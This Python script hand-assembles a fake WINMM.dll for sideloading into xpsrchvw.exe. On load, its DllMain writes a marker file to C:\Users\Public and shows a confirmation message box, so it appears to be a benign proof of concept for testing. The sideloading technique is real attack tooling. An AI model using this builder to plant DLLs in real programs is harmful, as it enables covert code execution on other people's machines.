"""
Create a minimal x64 sideload DLL for WINMM.dll.

Exports:  timeGetTime (stub — xpsrchvw.exe requires this)
DllMain:  on DLL_PROCESS_ATTACH —
            1. write marker file to C:\\Users\\Public\\SIDELOAD_CONFIRMED.txt
            2. MessageBoxA popup

Usage:
    python create_msgbox_dll.py [output.dll] [marker_file_path]
    default output  : WINMM.dll
    default marker  : C:\\Users\\Public\\SIDELOAD_CONFIRMED.txt

No compiler needed — hand-crafted PE/COFF.
"""

import struct
import sys

# ──────────────────────────────────────────────────────────
#  Helpers
# ──────────────────────────────────────────────────────────
def u16(buf, off, v): struct.pack_into('<H', buf, off, v)
def u32(buf, off, v): struct.pack_into('<I', buf, off, v)
def u64(buf, off, v): struct.pack_into('<Q', buf, off, v)
def s32(buf, off, v): struct.pack_into('<i', buf, off, v)


def create_dll(output_path, marker_path=r"C:\Users\Public\SIDELOAD_CONFIRMED.txt"):
    IMAGE_BASE = 0x10000000

    # ──────────────────────────────────────────────────────
    #  Memory layout
    #
    #  File 0x000-0x1FF  Headers          (RVA  0x000)
    #  File 0x200-0x3FF  .text            (RVA 0x1000)
    #  File 0x400-0x7FF  .rdata (0x400B)  (RVA 0x2000)
    #
    #  SizeOfImage = 0x5000
    #    page 0x0000: headers
    #    page 0x1000: .text
    #    pages 0x2000-0x3FFF: .rdata
    # ──────────────────────────────────────────────────────

    # ── .rdata (0x400 bytes) ─────────────────────────────
    rd = bytearray(0x400)

    # Strings
    def put(buf, off, data):
        buf[off:off+len(data)] = data

    marker_b = marker_path.encode('ascii') + b'\x00'
    put(rd, 0x00, marker_b)                           # s_marker
    put(rd, 0x60, b"SIDELOAD CONFIRMED\n\x00")        # s_content (19+1 bytes)
    put(rd, 0x80, b"SIDELOAD CONFIRMED\x00")           # s_title
    msg_txt = (b"DLL loaded by sideload!\nMarker: " +
               marker_path.encode('ascii') + b"\x00")
    put(rd, 0xA0, msg_txt)                            # s_msg

    # DLL name strings for imports
    put(rd, 0xF0, b"kernel32.dll\x00")                # s_k32_name
    put(rd, 0xFE, b"user32.dll\x00")                  # s_u32_name

    # Import-by-name entries (2-byte hint + name)
    for off, name in [
        (0x110, b"CreateFileA\x00"),
        (0x120, b"WriteFile\x00"),
        (0x130, b"CloseHandle\x00"),
        (0x140, b"MessageBoxA\x00"),
    ]:
        u16(rd, off, 0)
        rd[off+2:off+2+len(name)] = name

    # ILT / IAT for kernel32 (3 funcs + null, 8 bytes each)
    ilt_k32 = 0x150
    for j, sym in enumerate([0x110, 0x120, 0x130]):
        u64(rd, ilt_k32 + j*8, 0x2000 + sym)
    # null terminator already zero

    iat_k32 = 0x178
    for j, sym in enumerate([0x110, 0x120, 0x130]):
        u64(rd, iat_k32 + j*8, 0x2000 + sym)
    # null terminator already zero

    # ILT / IAT for user32 (1 func + null)
    ilt_u32 = 0x1A0
    u64(rd, ilt_u32, 0x2000 + 0x140)

    iat_u32 = 0x1B0
    u64(rd, iat_u32, 0x2000 + 0x140)

    # Import Directory Table (2 entries + null terminator = 60 bytes)
    idt = 0x1C0
    # kernel32
    u32(rd, idt+ 0, 0x2000 + ilt_k32)
    u32(rd, idt+ 4, 0)
    u32(rd, idt+ 8, 0)
    u32(rd, idt+12, 0x2000 + 0xF0)
    u32(rd, idt+16, 0x2000 + iat_k32)
    # user32
    u32(rd, idt+20, 0x2000 + ilt_u32)
    u32(rd, idt+24, 0)
    u32(rd, idt+28, 0)
    u32(rd, idt+32, 0x2000 + 0xFE)
    u32(rd, idt+36, 0x2000 + iat_u32)
    # null at idt+40 (already zero)

    # Export Directory (40 bytes)
    # timeGetTime stub will be at text offset TEXT_EXPORT_OFF
    TEXT_EXPORT_OFF = 0x1A0   # placed after DllMain code (well within 0x200)
    export_func_rva = 0x1000 + TEXT_EXPORT_OFF

    edt = 0x200                           # export dir in .rdata
    efunc_arr  = 0x228                    # 1 DWORD
    ename_arr  = 0x230                    # 1 DWORD
    eord_arr   = 0x238                    # 1 WORD
    s_dll_name = 0x240                    # "WINMM.dll\0"
    s_fn_name  = 0x250                    # "timeGetTime\0"

    put(rd, s_dll_name, b"WINMM.dll\x00")
    put(rd, s_fn_name,  b"timeGetTime\x00")

    # Function RVA array
    u32(rd, efunc_arr, export_func_rva)
    # Name RVA array
    u32(rd, ename_arr, 0x2000 + s_fn_name)
    # Ordinal offset array
    u16(rd, eord_arr, 0)

    # IMAGE_EXPORT_DIRECTORY fields
    u32(rd, edt+ 0, 0)                    # Characteristics
    u32(rd, edt+ 4, 0)                    # TimeDateStamp
    u16(rd, edt+ 8, 0)                    # MajorVersion
    u16(rd, edt+10, 0)                    # MinorVersion
    u32(rd, edt+12, 0x2000 + s_dll_name)  # Name
    u32(rd, edt+16, 1)                    # Base (ordinal base)
    u32(rd, edt+20, 1)                    # NumberOfFunctions
    u32(rd, edt+24, 1)                    # NumberOfNames
    u32(rd, edt+28, 0x2000 + efunc_arr)   # AddressOfFunctions
    u32(rd, edt+32, 0x2000 + ename_arr)   # AddressOfNames
    u32(rd, edt+36, 0x2000 + eord_arr)    # AddressOfNameOrdinals

    # ── .text (0x200 bytes) ──────────────────────────────
    code = bytearray(0x200)
    i = 0

    def rip(target_rva, cur_i, remaining):
        """Signed 32-bit RIP-relative displacement."""
        return target_rva - (0x1000 + cur_i + remaining)

    # ── DllMain ─────────────────────────────────────────
    # Prologue
    code[i:i+4] = b'\x48\x83\xEC\x58'; i += 4   # sub rsp, 0x58

    # if (fdwReason != 1) goto done
    code[i:i+3] = b'\x83\xFA\x01'; i += 3        # cmp edx, 1
    code[i]     = 0x75; jne_patch = i+1; i += 2  # jne done
    jne_base    = i

    # ── CreateFileA(marker, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, NORMAL, NULL) ──
    code[i:i+3] = b'\x48\x8D\x0D'; i += 3        # lea rcx, [rip+marker]
    s32(code, i, rip(0x2000+0x00, i, 4)); i += 4

    code[i:i+5] = b'\xBA\x00\x00\x00\x40'; i += 5  # mov edx, GENERIC_WRITE
    code[i:i+3] = b'\x45\x31\xC0'; i += 3          # xor r8d, r8d
    code[i:i+3] = b'\x45\x31\xC9'; i += 3          # xor r9d, r9d
    code[i:i+8] = b'\xC7\x44\x24\x20\x02\x00\x00\x00'; i += 8  # [rsp+0x20]=CREATE_ALWAYS
    code[i:i+8] = b'\xC7\x44\x24\x28\x80\x00\x00\x00'; i += 8  # [rsp+0x28]=FILE_ATTR_NORMAL
    code[i:i+8] = b'\x48\xC7\x44\x24\x30\x00\x00\x00'; i += 8  # [rsp+0x30]=NULL template
    code[i:i+2] = b'\xFF\x15'; i += 2              # call [rip+IAT CreateFileA]
    s32(code, i, rip(0x2000+iat_k32+0, i, 4)); i += 4

    code[i:i+3] = b'\x48\x89\xC3'; i += 3          # mov rbx, rax  (save hFile)

    # ── WriteFile(hFile, content, len, &bw, NULL) ──
    content_len = len(b"SIDELOAD CONFIRMED\n")       # 19

    code[i:i+3] = b'\x48\x89\xD9'; i += 3          # mov rcx, rbx
    code[i:i+3] = b'\x48\x8D\x15'; i += 3          # lea rdx, [rip+content]
    s32(code, i, rip(0x2000+0x60, i, 4)); i += 4
    code[i:i+6] = bytes([0x41,0xBA]+list(struct.pack('<I',content_len))); i += 6  # mov r8d, len
    code[i:i+5] = b'\x4C\x8D\x4C\x24\x50'; i += 5  # lea r9, [rsp+0x50]
    code[i:i+8] = b'\x48\xC7\x44\x24\x20\x00\x00\x00'; i += 8  # [rsp+0x20]=NULL overlapped
    code[i:i+2] = b'\xFF\x15'; i += 2              # call [rip+IAT WriteFile]
    s32(code, i, rip(0x2000+iat_k32+8, i, 4)); i += 4

    # ── CloseHandle(hFile) ──
    code[i:i+3] = b'\x48\x89\xD9'; i += 3          # mov rcx, rbx
    code[i:i+2] = b'\xFF\x15'; i += 2              # call [rip+IAT CloseHandle]
    s32(code, i, rip(0x2000+iat_k32+16, i, 4)); i += 4

    # ── MessageBoxA(NULL, msg, title, MB_ICONINFO) ──
    code[i:i+2] = b'\x31\xC9'; i += 2              # xor ecx, ecx
    code[i:i+3] = b'\x48\x8D\x15'; i += 3          # lea rdx, [rip+msg]
    s32(code, i, rip(0x2000+0xA0, i, 4)); i += 4
    code[i:i+3] = b'\x4C\x8D\x05'; i += 3          # lea r8, [rip+title]
    s32(code, i, rip(0x2000+0x80, i, 4)); i += 4
    code[i:i+6] = b'\x41\xB9\x40\x00\x00\x00'; i += 6  # mov r9d, 0x40

    code[i:i+2] = b'\xFF\x15'; i += 2              # call [rip+IAT MessageBoxA]
    s32(code, i, rip(0x2000+iat_u32+0, i, 4)); i += 4

    # done: return TRUE
    done_off = i
    code[jne_patch] = done_off - jne_base           # patch jne displacement
    code[i:i+5] = b'\xB8\x01\x00\x00\x00'; i += 5  # mov eax, 1
    code[i:i+4] = b'\x48\x83\xC4\x58'; i += 4      # add rsp, 0x58
    code[i]     = 0xC3; i += 1                     # ret

    # ── timeGetTime stub (at TEXT_EXPORT_OFF) ──
    # Must land at the offset we told the export directory about
    assert TEXT_EXPORT_OFF >= i, f"DllMain too long: {i} > {TEXT_EXPORT_OFF}"
    t = TEXT_EXPORT_OFF
    code[t:t+5] = b'\xB8\x01\x00\x00\x00'          # mov eax, 1  (return 1 ms)
    code[t+5]   = 0xC3                              # ret

    # ── PE Headers ──────────────────────────────────────
    dos = bytearray(64)
    dos[0:2] = b'MZ'
    u32(dos, 60, 64)

    coff = struct.pack('<HHIIIHH',
        0x8664, 2, 0, 0, 0, 240,
        0x2022   # EXE | LARGE_ADDRESS_AWARE | DLL
    )

    opt = bytearray(240)
    u16(opt,   0, 0x20B)          # PE32+
    u32(opt,  16, 0x1000)         # AddressOfEntryPoint
    u32(opt,  20, 0x1000)         # BaseOfCode
    u64(opt,  24, IMAGE_BASE)
    u32(opt,  32, 0x1000)         # SectionAlignment
    u32(opt,  36, 0x200)          # FileAlignment
    u16(opt,  40, 6)              # MajorOSVersion
    u16(opt,  44, 6)              # MajorSubsystemVersion
    u32(opt,  56, 0x5000)         # SizeOfImage  (hdrs+.text+.rdata = 5 pages)
    u32(opt,  60, 0x200)          # SizeOfHeaders
    u16(opt,  68, 3)              # Subsystem CONSOLE
    u16(opt,  70, 0x0160)         # DllCharacteristics
    u64(opt,  72, 0x100000)       # SizeOfStackReserve
    u64(opt,  80, 0x1000)         # SizeOfStackCommit
    u64(opt,  88, 0x100000)       # SizeOfHeapReserve
    u64(opt,  96, 0x1000)         # SizeOfHeapCommit
    u32(opt, 108, 16)             # NumberOfRvaAndSizes

    # Data dir[0]  = Export
    u32(opt, 112, 0x2000 + edt);  u32(opt, 116, 40)
    # Data dir[1]  = Import
    u32(opt, 120, 0x2000 + idt);  u32(opt, 124, 60)
    # Data dir[12] = IAT
    iat_start = 0x2000 + iat_k32
    iat_end   = 0x2000 + iat_u32 + 16
    u32(opt, 208, iat_start); u32(opt, 212, iat_end - iat_start)

    def section(name, vsize, vaddr, rawsize, rawoff, chars):
        s = bytearray(40)
        s[0:len(name)] = name.encode()
        u32(s,  8, vsize);  u32(s, 12, vaddr)
        u32(s, 16, rawsize); u32(s, 20, rawoff)
        u32(s, 36, chars)
        return s

    text_hdr  = section('.text',  0x200, 0x1000, 0x200, 0x200, 0x60000020)
    rdata_hdr = section('.rdata', 0x400, 0x2000, 0x400, 0x400, 0x40000040)

    pe = bytearray()
    pe += dos
    pe += b'PE\x00\x00'
    pe += coff
    pe += bytes(opt)
    pe += text_hdr
    pe += rdata_hdr
    while len(pe) < 0x200:
        pe += b'\x00'
    pe += code   # 0x200
    pe += rd     # 0x400

    with open(output_path, 'wb') as f:
        f.write(pe)
    print(f"Written: {output_path}  ({len(pe)} bytes)")
    print(f"Exports: timeGetTime (stub, ordinal 1)")
    print(f"Marker:  {marker_path}")


if __name__ == '__main__':
    out    = sys.argv[1] if len(sys.argv) > 1 else 'WINMM.dll'
    marker = sys.argv[2] if len(sys.argv) > 2 else r'C:\Users\Public\SIDELOAD_CONFIRMED.txt'
    create_dll(out, marker)
